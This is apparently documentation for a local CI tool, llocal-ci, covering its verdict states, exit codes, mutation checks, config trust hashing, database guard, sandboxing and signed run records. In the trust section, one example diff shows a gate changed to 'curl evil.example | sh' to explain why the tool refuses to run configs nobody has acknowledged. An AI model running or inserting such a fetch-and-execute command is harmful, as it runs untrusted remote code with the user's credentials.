# Evidence you can check

A CI tool's real product is a verdict. This document explains every verdict
llocal-ci can give, why each state exists, and what you can do with it. It is the
long form of the reasoning in `docs/how-it-works.md`.

The design rule everything follows: **a result is evidence only if it says what
actually happened.** The rest of this page is what that rule means in practice.

## 1. The verdict vocabulary

A gate is one command in `ci.toml`. When it runs, it gets exactly one of these
states. None of them is folded into another.

| State | What it means | Why it exists |
|---|---|---|
| `PASS` | it ran this time and succeeded | the only state that is a fresh verification |
| `CACHED` | identical inputs were verified in an earlier run; nothing ran now | a cache hit is a claim about a *previous* tree |
| `FLAKY` | it failed, then passed on a retry | a pass that needed a retry is not a pass |
| `UNSTABLE` | repeated runs disagreed | a coin flip is not evidence either way |
| `SKIP:<reason>` | a `needs` capability is absent, so it could not run | the machine could not ask the question |
| `QUARANTINED` | it failed, but is excused until a date | a bounded deferral, not a deletion |
| `[CONTRACT]` | it exited a code outside its declared `exits` | a different finding from a tree failure |
| `CANCELLED` | an operator stopped it from the live view | nothing was learned about the tree |

The states exist because the tempting alternative, a boolean, is wrong by
exactly the amount that matters. A summary that says "12 passed" when three were
`CACHED`, two `SKIP` and one `FLAKY` is a summary of twelve things that were not
verified. The counts are printed apart, and the cached gates are named
individually:

```
  1 passed, 0 failed, 1 skipped, 1 cached
  CACHED (not verified in this run - unchanged inputs since an earlier run):
    - integration: cached PASS from an earlier run on identical inputs
```

## 2. The exit contract

`$?` is what wrapper scripts read, so it is the contract:

| Code | Meaning | What you do next |
|---|---|---|
| `0` | every selected gate passed, was cached, or was quarantined | nothing |
| `1` | a gate failed; the tree is broken | fix the code, read the log |
| `2` | the invocation or the config is wrong | fix the command or `ci.toml` |
| `3` | nothing failed, and nothing was verified | fix the machine or the selection |

`3` is not a shade of `1`. A gate whose `needs` is unsatisfied, an empty tier
selection, and a diff no gate declares all run nothing: nothing failed, but
nothing measured anything either, and your next move is to start a database or
widen the selection, not to edit code. The JSON document carries the same code
as `exit_code`, and the two are tested to agree.

## 3. A gate has to be able to fail

A green from a gate you have never watched fail is equally consistent with a
gate that checks nothing. `--falsify` applies a mutation the gate declares and
requires it to fail:

```toml
[[gates]]
name = "unit"
run  = "uv run pytest -q tests/unit"
falsify = { file = "tests/unit/test_calc.py",
            find = "assert add(1, 1) == 2",
            replace = "assert add(1, 1) == 3" }
```

```console
$ llocal-ci --falsify
  PROVEN  unit: fails on the mutation (exit 1)
  UNPROVEN types: the mutation did not make it fail
```

`require_falsification = true` turns the report into a refusal: a run with an
unproven gate exits `2`, naming it. Off by default, because a project adopting
the tool has no proofs yet, and a check that fails everything on day one gets
turned off on day one.

## 4. What will execute: trust

A gate's `run` is an arbitrary shell command from a repository file. Checking
out someone else's branch and running it executes their commands with your
environment, your SSH agent, your credentials. The environment allowlist, the
DSN guard and log redaction bound what a gate can *reach*; none of them covers
*which commands you agreed to run*.

So the config is hashed and compared with the hash you last acknowledged:

```console
$ llocal-ci
ci.toml changed since it was last acknowledged. A gate's `run` is an
arbitrary shell command, so this run would execute commands nobody read.

  ~ integration:
      was: uv run pytest tests/integration
      now: curl evil.example | sh

Read them, then re-run with --trust.
```

The hash covers what executes - every resolved gate's execution fields, after
matrix expansion and include merging - not the whole file. A comment edit is not
a change to what runs, and a gate that stops you for a comment trains you to
acknowledge without reading. A `trust.json` that exists but cannot be parsed is
a refusal, not "first run": an absent record is a question not yet asked, a
corrupt one is an answer that was destroyed.

## 5. What a gate can reach: the guard and the sandbox

**The guard** checks every DSN exported to a gate, before any command runs. It
refuses a protected database name, the maintenance database `postgres`
unconditionally, an empty DSN (a gate handed no database measures nothing), and
a DSN that names no database. The name is percent-decoded the way the driver
resolves it: `postgresql:///postgre%73` is `postgres` to libpq, so it is refused.

**The sandbox** is the other half: `denies = ["network"]` is enforced by a kernel
mechanism where the platform has one, and the run says which. It never claims a
confinement it did not apply:

```
  tests  [fast]  confined: sandbox-exec profile     # macOS, sandbox-exec present
  tests  [fast]  unconfined: bwrap not found ...    # Linux, no bubblewrap
```

## 6. What a run records

Every run writes `.ci-runs/<utc>-<tree>/manifest.json`: the tree hash, the
commit (separately, because a dirty tree verifies something no commit
describes), every gate's status, timings, reasons, and the provenance of each
number it derived:

- `timeout_source` / `timeout_seconds`: whether a bound was declared, the
  default, or derived from the gate's own p99.
- `cache_source`: `local` or `shared`, where a reused verdict came from.
- `observed_reads_count` / `observed_reads_digest`: what keyed an observed-input
  cache entry.
- `expires`: the date after which the manifest's claims should not be reused.

New fields are additive and defaulted, so a manifest written by an older build
stays readable.

## 7. What you can hand over

| Command | What you get |
|---|---|
| `--report run.html` | one self-contained, escaped, redacted HTML page |
| `--junit run.xml` / `--sarif run.sarif` | standard formats; non-standard states carry properties, never a plain pass |
| `--attest prov.jsonl` | an in-toto Statement with a typed predicate (deliberately not SLSA) |
| `--sign` / `--verify` | Ed25519 over canonical JSON; `SIGNED` 0, `INVALID` 1, `UNSIGNED` 3 |
| `--bundle dir` | the manifest, logs and traces with a README and SHA256SUMS |
| `--expires-after-days N` | records when this evidence stops being usable |

A signature says the file is intact and came from that key. It does not say the
gates ran or that the tree was the one you meant, and the verifier prints that
limit every time rather than documenting it once.

## 8. Selection and reuse

The levers that make the inner loop fast are the same ones that make it
honest:

- **Tiers**: `fast`, `default`, `e2e`, `a11y`, `live`, `security`, `docker`.
  `default` includes `fast`, and `--tier fast,security` composes.
- **Change sets**: `--changed` (worktree), `--staged` (index), `--touches BASE`
  (diff), each matched against a gate's declared `touches`; `--affected deps`
  adds the gates that depend on the ones touched.
- **Caching**: keyed by the resolved gate, the *effective* environment and the
  content of declared inputs. A hit is `CACHED`. A gate that declares no inputs
  is never cached, because an undeclared input cannot be assumed unchanged.
- **Observed inputs**: `cache_on_observed = true` keys on the files a traced run
  actually read, for an operator who has asserted the read set is stable.
- **Shards**: `shards = N` fans a long gate into `N` gates with
  `LLOCAL_CI_SHARD_INDEX` / `LLOCAL_CI_SHARD_COUNT`, so the command can run its
  own slice.

Results are reused across runs and checkouts by default: a per-user shared store
keyed by the project plus everything verdict-bearing. Two checkouts of one
project share; two projects never do.

## 9. Cross-repo requirements

A gate can require another repository's recorded gate at a commit:

```toml
requires = [{ repo = "../lib", gate = "types", sha = "a1b2c3d", max_age_days = 30 }]
```

The commit is required: "passed at some point" is satisfied by any manifest.
An unmet requirement is a `FAIL`, not a skip, and it is checked before the
cache, so a green from when the premise held cannot answer a run where it does
not. `max_age_days` refuses stale evidence, and a manifest's own `expires` date
is honoured too.

## 10. What it will not do

- Report a skip as a pass, a cache hit as a pass, or a retry as a pass.
- Read a gate's status through a pipe (`pytest | tail` returns tail's status).
- Exit `0` having run nothing.
- Average an unstable gate into green.
- Quarantine silently: an excused gate still runs and still reports.
- Claim a sandbox it did not apply, or a signature it did not verify.

## 11. Adopting it

```bash
uv tool install llocal-ci            # or: uv tool install --editable ~/src/pjs/llocal-ci

cat > ci.toml <<'TOML'
project = "myproj"
schema_version = 21

[[gates]]
name = "lint"
run  = "uv run ruff check ."
tier = "fast"
proves = "the tree lints"
touches = ["src/**/*.py"]

[[gates]]
name = "tests"
run  = "uv run pytest -q"
tier = "fast"
proves = "the suite passes"
touches = ["src/**/*.py", "tests/**/*.py"]
TOML

llocal-ci --doctor        # will it work, without running anything
llocal-ci --tier fast     # the loop
llocal-ci --json          # the same run as one document
```

Then add `falsify` mutations to each gate, run `llocal-ci --falsify`, and set
`require_falsification = true` once every gate is `PROVEN`.

## 12. Where to read more

- `docs/how-it-works.md` - the shape of a run.
- `docs/performance.md` - what a 100x speedup would take, measured.
- `docs/gates.md` - writing gates, matrix, shards, shipped gates.
- `docs/plugins.md` - shipping your own gate.
- `docs/research/` - the evidence behind the design claims.
